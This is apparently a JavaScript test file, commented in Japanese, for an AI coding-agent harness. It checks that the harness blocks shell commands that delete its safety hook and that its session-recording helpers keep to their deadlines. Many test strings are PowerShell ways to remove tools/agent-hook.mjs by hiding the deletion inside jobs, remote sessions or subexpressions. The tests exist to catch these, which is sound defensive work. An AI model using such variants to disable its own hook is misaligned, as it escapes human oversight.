  for (const runner of ['Invoke-Command', '&']) assert.equal(await judge(`${runner} { Set-Location apps\\x }; Remove-Item tools\\agent-hook.mjs`, root), null, runner);
  await denied('Start-Job { Set-Location ..\\..; Remove-Item tools\\agent-hook.mjs }', below);
  await denied('Start-Job { Remove-Item tools\\agent-hook.mjs }', root);
  await denied('Start-Job { Remove-Item agent-hook.mjs } -WorkingDirectory tools', root);
  await denied('Start-Job { Remove-Item agent-hook.mjs } -WorkingDirectory:..\\..\\tools', below);
  assert.equal(await judge('Start-Job { Set-Location ..\\.. }; Remove-Item tools\\agent-hook.mjs', below), null);
});

// Start-Job・Start-ThreadJob の -InitializationScript と ScriptBlock は同じ runspace で走り、場所を共有する。
// InitializationScript は書いた順に関係なく先に走る。遠隔の旗・位置の ComputerName の Invoke-Command の { } は外を動かさず、同じ -Session の { } は場所を共有する。
test('-InitializationScript の Set-Location の後の ScriptBlock の削除を、移った先で判定する', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/x'), { recursive: true });
  const below = join(root, 'apps/x');
  const judge = (command, cwd) => productShellDenial(root, command, { cwd }, 'powershell');
  const denied = async (command, cwd) => assert.match(await judge(command, cwd) ?? '', /シェルからも/, `${cwd === root ? 'root' : 'apps/x'}: ${command}`);
  for (const runner of ['Start-Job', 'Start-ThreadJob']) {
    await denied(`${runner} -InitializationScript { Set-Location '${root}' } { Remove-Item tools\\agent-hook.mjs }`, below);
    await denied(`${runner} -InitializationScript { Set-Location '${root}\\tools' } -ScriptBlock { Remove-Item agent-hook.mjs }`, root);
    await denied(`${runner} { Remove-Item agent-hook.mjs } -InitializationScript { Set-Location tools }`, root);
  }
  await denied('Start-Job { Remove-Item agent-hook.mjs } { Set-Location tools }', root);
  await denied('Start-Job -InitializationScript { Set-Location agent-hook-dir } -ScriptBlock { Remove-Item agent-hook.mjs } -WorkingDirectory tools', root);
  // 遠隔の { } の中の移動は外を動かさない。同じ -Session の変数の { } は場所を共有する。
  for (const runner of ['Invoke-Command -ConnectionUri http://x', 'Invoke-Command -VMId 1', 'Invoke-Command localhost']) await denied(`${runner} { Set-Location apps\\x }; Remove-Item tools\\agent-hook.mjs`, root);
  await denied(`Invoke-Command -Session $s { Set-Location '${root}' }; Invoke-Command -Session $s { Remove-Item tools\\agent-hook.mjs }`, below);
  assert.equal(await judge(`Invoke-Command -Session $s { Set-Location '${root}' }; Invoke-Command -Session $t { Remove-Item tools\\agent-hook.mjs }`, below), null);
});

// PowerShell の配列の部分式 @( … ) は、中身を今のシェルで実行する（Windows PowerShell 5.1 で観測）。
test('PowerShell の @( … ) の中の安全装置の削除を止め、スプラット・引用の中・無害な @( … ) は止めない', async t => {
  const root = await fixture(t);
  for (const command of ['@(Remove-Item tools\\agent-hook.mjs)', '$x = @(Remove-Item tools\\agent-hook.mjs)', 'foo -x @(Remove-Item tools\\agent-hook.mjs)',
    'Write-Output @(Remove-Item tools\\agent-hook.mjs)', '@(@(Remove-Item tools\\agent-hook.mjs))']) {
    assert.match(await productShellDenial(root, command, { cwd: root }, 'powershell') ?? '', /シェルからも/, command);
  }
  for (const command of ['Remove-Item @args', 'Write-Output "@(Remove-Item tools\\agent-hook.mjs)"', "Write-Output '@(Remove-Item tools\\agent-hook.mjs)'", '@(Get-ChildItem tools)', '$a = @()']) {
    assert.equal(await productShellDenial(root, command, { cwd: root }, 'powershell'), null, command);
  }
});

// ---- 予算の外の記録の補助（trackBaseline・trackEdits・trackCommand）は、hook の残りの時間（deadline）の内で打ち切る ----
// hook（tools/agent-hook.mjs）は起動から RECORD_DEADLINE_MS（tools/lib/hook-policy.mjs）を deadline にして渡す。ここでは deadline を直に渡して確かめる。
const stateFile = (root, session) => join(root, '.harness/runtime/edits', `${sha256(session)}.json`);
const readJsonOr = async (path, fallback = null) => { try { return JSON.parse(await readFile(path, 'utf8')); } catch { return fallback; } };

test('記録の補助は deadline を過ぎていたら始めない（編集・記録の操作・Git の基準のどれも書かない）', async t => {
  const root = await fixture(t);
  const input = { session_id: 'late-1', cwd: root };
  const past = { deadline: Date.now() - 1 };
  await trackBaseline(root, input, past);
  await trackEdits(root, input, 'write', [join(root, 'src/a.ts')], past);
  await trackCommand(root, input, 'node tools/harness.mjs log --summary x', past);
  assert.equal(await readJsonOr(stateFile(root, 'late-1')), null, '何も書かない');
  // deadline の内なら今までどおり書く。
  const later = { deadline: Date.now() + 60_000 };
  await trackEdits(root, input, 'write', [join(root, 'src/a.ts')], later);
  await trackCommand(root, input, 'node tools/harness.mjs log --summary x', later);
  const state = await readJsonOr(stateFile(root, 'late-1'));
  assert.deepEqual(Object.keys(state.edits), ['src/a.ts']);
  assert.deepEqual(state.records.map(record => record.log), [true]);
  assert.equal(state.incomplete, undefined);
});

test('記録の lock の待ちは deadline で打ち切る（2 秒待たない）', async t => {
  const root = await fixture(t);
  const input = { session_id: 'locked-1', cwd: root };
  const file = stateFile(root, 'locked-1');
  await mkdir(dirname(file), { recursive: true });
  // 生きている持ち主（この process）の lock を置く（捨てられた lock とみなされない）。
  await writeFile(`${file}.lock`, JSON.stringify({ pid: process.pid, host: hostname(), createdAt: new Date().toISOString(), token: 'held-by-test' }));
  const started = performance.now();
  await trackEdits(root, input, 'write', [join(root, 'src/a.ts')], { deadline: Date.now() + 300 }).catch(() => {});
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1200, `${elapsed.toFixed(0)} ms`);
  t.diagnostic(`lock の待ち: ${elapsed.toFixed(0)} ms`);
  await rm(`${file}.lock`, { force: true });
});

test('書き込み先が多い編集の記録は deadline でループの途中でも打ち切り、記録しきれなかったことを残して終了時に作業メモを求める', async t => {
  const root = await fixture(t);
  const input = { session_id: 'many-1', cwd: root };
  const targets = Array.from({ length: 5000 }, (_, index) => join(root, `src/f${index}.ts`));
  const started = performance.now();
  await trackEdits(root, input, 'apply_patch', targets, { deadline: Date.now() + 300 });
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1500, `${elapsed.toFixed(0)} ms`);
  t.diagnostic(`5000 件の書き込み先: ${elapsed.toFixed(0)} ms`);
  const state = await readJsonOr(stateFile(root, 'many-1'));
  assert.ok(state?.incomplete?.at, '記録しきれなかった印');
  assert.ok(Object.keys(state.edits).length < targets.length, `${Object.keys(state.edits).length} 件`);
  // 記録しきれなかった時は、変更の数を確かめられないので 3 件を超える変更と同じく作業メモを求める（書き込み先のファイルはまだ無くても）。
  const reason = await stopRecordCheck(root, input);
  assert.match(reason ?? '', /hook の時間の内に記録しきれませんでした/);
  assert.match(reason ?? '', /作業メモを残してください/);
  // 印の後に作業ログを書けば解除する。
  await trackCommand(root, input, 'node tools/harness.mjs log --summary x');
  await appendWorkLog(root, { summary: '多くのファイルを足した' });
  assert.equal(await stopRecordCheck(root, input), null);
});

test('要件の正本の組の指紋は、締め切りを過ぎた・上限を超えた時は取らず、Git の基準と記録は今までどおり残し、編集の印で判定する', async t => {
  const root = await fixture(t);
  const set = 'docs/product/requirements', product = `${set}/00-製品.md`;
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n');
  assert.match(await requirementsFingerprint(root) ?? '', /^[0-9a-f]{64}$/, '締め切りの内なら取る');
  assert.equal(await requirementsFingerprint(root, { deadline: Date.now() - 1 }), null, '締め切りを過ぎたら取らない');
  // 形 2 の文書が多い（201 件）案件が形 3 を足しても、指紋を取り、形 3 の文書の変更が指紋に乗る（直下の .md も全体の上限 2000 の中で数える）。
  const many = await fixture(t);
  await Promise.all(Array.from({ length: 201 }, (_, index) => put(many, `${set}/x${index}.md`, '---\ndoc_format: 2\n---\n')));
  assert.match(await requirementsFingerprint(many) ?? '', /^[0-9a-f]{64}$/, '形 2 だけが 201 件でも取る');
  const before = await requirementsFingerprint(many);
  await put(many, `${set}/zz-製品.md`, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n');
  const added = await requirementsFingerprint(many);
  assert.match(added ?? '', /^[0-9a-f]{64}$/, '形 2 が 201 件ある組に形 3 を足しても取る');
  assert.notEqual(added, before, '形 3 の文書を足せば指紋が変わる');
  // 形 2 の文書だけの変更は指紋に乗らない（形は先頭だけを読んで決める）。
  await put(many, `${set}/x0.md`, '---\ndoc_format: 2\n---\n\n追記。\n');
  assert.equal(await requirementsFingerprint(many), added, '形 2 の文書の変更は数えない');
  // 本文が先頭の読み取りの量（4KB）より長い形 3 の文書も、front matter で形 3 と分かり、変更が指紋に乗る。
  await put(many, `${set}/zz-製品.md`, `---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n\n${'あ'.repeat(20_000)}\n`);
  assert.notEqual(await requirementsFingerprint(many), added, '長い形 3 の文書の変更も指紋に乗る');
  // 見るファイルの数の上限（2000）を超える組。
  // 一度に開くファイルの数を抑えて 100 件ずつ書く（macOS の既定の上限 256 を超えない）。
  await mkdir(join(root, `${set}/表示`), { recursive: true });
  for (let start = 0; start < 2001; start += 100) {
    await Promise.all(Array.from({ length: Math.min(100, 2001 - start) }, (_, index) => writeFile(join(root, `${set}/表示/v${start + index}.md`), 'x')));
  }
  assert.equal(await requirementsFingerprint(root), null, 'ファイルが多すぎれば取らない');
  // 指紋を取れなくても、Git の基準は残し、記録しきれなかった印は付けない（記録の要求を増やさない）。
  const input = { session_id: 'fingerprint-1', cwd: root };
  await trackBaseline(root, input, { deadline: Date.now() + 60_000 });
  const state = await readJsonOr(stateFile(root, 'fingerprint-1'));
  assert.ok(state?.baseline?.at, 'Git の基準は残す');
  assert.equal(state.incomplete, undefined, '記録しきれなかった印は付けない');
  assert.equal(state.requirements?.fingerprint, undefined, '指紋は残さない');
  assert.equal(await requirementsChanged(root, input), false);
  assert.equal(await stopRecordCheck(root, input), null, '変更の無い応答の終了は今までどおり');
  // 編集ツールの印は今までどおり効く（組のファイルを編集ツールで直せば、変わったと分かる）。
  const second = { session_id: 'fingerprint-2', cwd: root };
  await trackBaseline(root, second, { deadline: Date.now() + 60_000 });
  await trackEdits(root, second, 'write', [join(root, product)], { deadline: Date.now() + 60_000 });
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n\n追記。\n');
  const later = new Date(Date.now() + 5000);
  await utimes(join(root, product), later, later);
  assert.equal(await requirementsChanged(root, second), true);
});

test('組の指紋は、まとめて読んでも 1 件ずつ読んだ時と同じ値（形 3 と下のフォルダーのファイルの相対パス・大きさ・更新時刻を並べた一覧の sha256）', async t => {
  const root = await fixture(t);
  const set = 'docs/product/requirements';
  const counted = [];
  // まとまり（32 件）をまたぐ数の、形 3・形 2・形の無い直下の .md と、直下の .md 以外、下のフォルダー（2 段）のファイル。
  for (let index = 0; index < 40; index += 1) { await put(root, `${set}/p${index}.md`, `---\ndoc_format: 3\npart: p${index}\n---\n# p${index}\n${'x'.repeat(index)}\n`); counted.push(`p${index}.md`); }
  for (let index = 0; index < 40; index += 1) await put(root, `${set}/q${index}.md`, index % 2 ? '---\ndoc_format: 2\n---\n' : '# 形の無い文書\n');
  await put(root, `${set}/索引.json`, '{}'); counted.push('索引.json');
  for (let index = 0; index < 35; index += 1) { await put(root, `${set}/表示/v${index}.md`, `# v${index}\n`); counted.push(`表示/v${index}.md`); }
  await put(root, `${set}/表示/深い/w.md`, '# w\n'); counted.push('表示/深い/w.md');
  const rows = [];
  for (const name of counted) {
    const info = await stat(join(root, set, name));
    rows.push(`${name}\t${info.size}\t${info.mtimeMs}`);
  }
  assert.equal(await requirementsFingerprint(root), sha256(rows.sort().join('\n')));
});

test('終了時に組の指紋を取り直す時も締め切りを守り、過ぎて取れない時は指紋では変わったと数えず、編集の印だけで判定する（止めない側）', async t => {
  const root = await fixture(t);
  const set = 'docs/product/requirements', product = `${set}/00-製品.md`, shared = `${set}/共有/用語.md`;
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n');
  await put(root, shared, '# 用語\n');
  const input = { session_id: 'fingerprint-late-1', cwd: root };
  await trackBaseline(root, input, { deadline: Date.now() + 60_000 });
  assert.match((await readJsonOr(stateFile(root, 'fingerprint-late-1')))?.requirements?.fingerprint ?? '', /^[0-9a-f]{64}$/, '前提: 応答の最初の指紋がある');
  // 編集ツールを通らない変更（シェルでの写し）は、締め切りの内なら指紋の違いで分かる。
  await put(root, `${set}/共有/新しい用語.md`, '# 新しい用語\n');
  assert.equal(await requirementsChanged(root, input), true, '締め切りの内なら指紋の違いで分かる');
  // 締め切りを過ぎていれば指紋を取らず（null）、指紋では変わったと数えない。編集の印も無いので false（点検しない）。
  assert.equal(await requirementsChanged(root, input, { deadline: Date.now() - 1 }), false, '締め切りを過ぎたら指紋では数えない');
  // 編集ツールの印は締め切りを過ぎても効く（印を付けた組のファイルがその後に変われば true）。
  await trackEdits(root, input, 'write', [join(root, product)], { deadline: Date.now() + 60_000 });
  await put(root, product, '---\ndoc_format: 3\npart: 製品\nstatus: draft\n---\n# 製品\n\n追記。\n');
  const later = new Date(Date.now() + 5000);
  await utimes(join(root, product), later, later);
  assert.equal(await requirementsChanged(root, input, { deadline: Date.now() - 1 }), true, '編集の印は締め切りに依らず効く');
});

test('Git の基準の締め切りは deadline に合わせる（遅い git status を deadline で打ち切る）', needsGit, async t => {
  const root = await fixture(t);
  await put(root, 'src/a.ts', 'x\n');
  await gitInit(root);
  // fsmonitor の hook で git status を遅くする（sh -c に渡る残りの引数は # で読み飛ばす）。
  git(root, 'config', 'core.fsmonitor', 'sleep 4 #');
  const input = { session_id: 'git-slow-1', cwd: root };
  const started = performance.now();
  await trackBaseline(root, input, { deadline: Date.now() + 700 });
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1800, `${elapsed.toFixed(0)} ms（GIT_CALL_MS の 2.5 秒まで待っていない）`);
  t.diagnostic(`遅い git の基準: ${elapsed.toFixed(0)} ms`);
  // 締め切りで切れた Git の基準は保存せず（Git を使えなかった基準として残すと、その応答の残りで Git による数えが止まる）、
  // 記録しきれなかった印を残す（終了時に作業メモを求める）。
  const state = await readJsonOr(stateFile(root, 'git-slow-1'));
  assert.equal(state?.baseline, undefined, '切れた基準は保存しない');
  assert.match(state?.incomplete?.reason ?? '', /Git/);
  assert.match(await stopRecordCheck(root, input) ?? '', /作業メモを残してください/);
});

test('締め切りの直前（書き終えるための時間の内）では、Git の基準・編集の記録を始めず、記録しきれなかった印を残して終了時に作業メモを求める', needsGit, async t => {
  for (const kind of ['baseline', 'edits']) {
    const root = await fixture(t);
    for (let index = 0; index < 6; index += 1) await put(root, `src/f${index}.ts`, `x${index}\n`);
    await gitInit(root);
    const input = { session_id: `window-${kind}`, cwd: root };
    // 締め切りまで 100 ms（書き終えるための 200 ms の内）。
    const window = { deadline: Date.now() + 100 };
    if (kind === 'baseline') await trackBaseline(root, input, window);
    else await trackEdits(root, input, 'write', [join(root, 'src/f0.ts')], window);
    const state = await readJsonOr(stateFile(root, `window-${kind}`));
    assert.ok(state?.incomplete?.at, `${kind}: 記録しきれなかった印`);
    assert.equal(state.baseline, undefined, `${kind}: Git を走らせない基準は保存しない`);
    assert.deepEqual(Object.keys(state.edits), [], `${kind}: 編集は覚えない`);
    // その後のシェルでの改名（Git でしか数えられない）があっても、終了時の確認を抜けない。
    for (let index = 0; index < 6; index += 1) await rename(join(root, `src/f${index}.ts`), join(root, `src/g${index}.ts`));
    assert.match(await stopRecordCheck(root, input) ?? '', /hook の時間の内に/, kind);
  }
});

// 元の正規表現（2 乗の時間がかかる）。結果を今の読み方（commandRecords）と比べる。
const OLD_NODE_RECORD = /\bnode(?:\.exe)?["']?\s+["']?(?:[^\s"';&|]*[\\/])?tools[\\/]harness\.mjs["']?\s+(?:session\s+(?:checkpoint|close)\b[^\n;&|]*?--id(?:=|\s+)["']?([^\s"';&|]+)|(log)\b|session\s+(start)\b)/gi;
const OLD_NPM_RECORD = /\bnpm(?:\.cmd)?\s+run\s+session:(?:checkpoint|close)\b[^\n;&|]*?--id(?:=|\s+)["']?([^\s"';&|]+)/gi;
const OLD_NPM_START = /\bnpm(?:\.cmd)?\s+run\s+session:start\b/gi;
const oldRecords = text => [
  ...[...text.matchAll(OLD_NODE_RECORD)].map(match => match[2] ? { log: true } : match[3] ? { start: true } : { session: match[1] }),
  ...[...text.matchAll(OLD_NPM_RECORD)].map(match => ({ session: match[1] })),
  ...[...text.matchAll(OLD_NPM_START)].map(() => ({ start: true })),
];

test('記録の操作の読み取り（commandRecords）は元の正規表現と同じ結果を返す（固定の形と乱数の 2 万件）', () => {
  const fixed = [
    'node tools/harness.mjs session checkpoint --id S-1 --summary x', 'npm run session:close -- --id=S-2', 'node tools/harness.mjs log --summary x',
    'node tools/harness.mjs session start --title x', 'npm run session:start', 'node "x/tools/harness.mjs" session close --summary "a" --id \'S-3\'',
    'node tools/harness.mjs session checkpoint --summary x; --id S-4', 'node tools/harness.mjs session checkpoint --summary x\n--id S-5',
    'npm run session:close --id\nS-6', 'node.exe tools\\harness.mjs session close --id S-7 && npm run session:checkpoint --id S-8 | npm run session:start',
    'node tools/harness.mjs session checkpoint npm run session:close --id S-9', 'NODE TOOLS/HARNESS.MJS LOG', 'node tools/harness.mjs session close --id --id=S-10',
  ];
  for (const text of fixed) assert.deepEqual(commandRecords(text), oldRecords(text), JSON.stringify(text));
  // 語の片と、記録の操作の頭・旗の片を混ぜて並べる（頭と --id が同じ段・別の段・無い形がどれも出るように）。
  const pieces = ['node', 'node.exe', 'npm', 'npm.cmd', 'run', 'session:close', 'session:checkpoint', 'session:start', 'session', 'checkpoint', 'close', 'start',
    'log', 'logx', 'tools/harness.mjs', 'x/tools/harness.mjs', 'tools\\harness.mjs', '"tools/harness.mjs"', "'", '"', '--id', '--id=', '--idx', 'S-1', 'abc',
    ';', '&', '|', '\n', ' ', '  ', '\t', '=',
    'node tools/harness.mjs', 'node "tools/harness.mjs"', 'node.exe x/tools\\harness.mjs', 'npm run session:close', 'npm run session:checkpoint', 'npm.cmd run session:start',
    'session checkpoint', 'session close', 'session start', 'session\tclose', '--id S-2', '--id=S-3', "--id 'S-4'", '--id\nS-5', '--summary x'];
  let seed = 20351120;
  const random = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
  const seen = { session: 0, log: 0, start: 0 };
  for (let round = 0; round < 20000; round += 1) {
    const length = Math.floor(random() * 16);
    const text = Array.from({ length }, () => pieces[Math.floor(random() * pieces.length)]).join(random() < 0.8 ? ' ' : '');
    const records = commandRecords(text);
    assert.deepEqual(records, oldRecords(text), JSON.stringify(text));
    for (const record of records) seen[record.session ? 'session' : record.log ? 'log' : 'start'] += 1;
  }
  // 乱数の形が、3 種類の記録をどれも十分に含む。
  for (const [kind, count] of Object.entries(seen)) assert.ok(count >= 100, `${kind}: ${count} 件`);
});

test('記録の操作の読み取りは、24.9 万字でも長さに比例する時間で終わる（4 倍の長さで時間が 8 倍より小さい）', t => {
  const fill = (unit, length) => unit.repeat(Math.ceil(length / unit.length)).slice(0, length);
  const timeOf = text => {
    let best = Infinity;
    for (let round = 0; round < 3; round += 1) {
      const started = performance.now();
      commandRecords(text);
      best = Math.min(best, performance.now() - started);
    }
    return best;
  };
  for (const unit of ['npm run session:close ', 'node tools/harness.mjs session checkpoint ', 'node tools/harness.mjs session close --idx ', 'npm run session:checkpoint --id']) {
    const small = timeOf(fill(unit, 62250)), large = timeOf(fill(unit, 249000));
    assert.ok(large < Math.max(small, 20) * 8, `${JSON.stringify(unit)}: 6.2 万字 ${small.toFixed(0)} ms、24.9 万字 ${large.toFixed(0)} ms`);
    t.diagnostic(`${JSON.stringify(unit)}: 6.2 万字 ${small.toFixed(1)} ms、24.9 万字 ${large.toFixed(1)} ms`);
  }
});
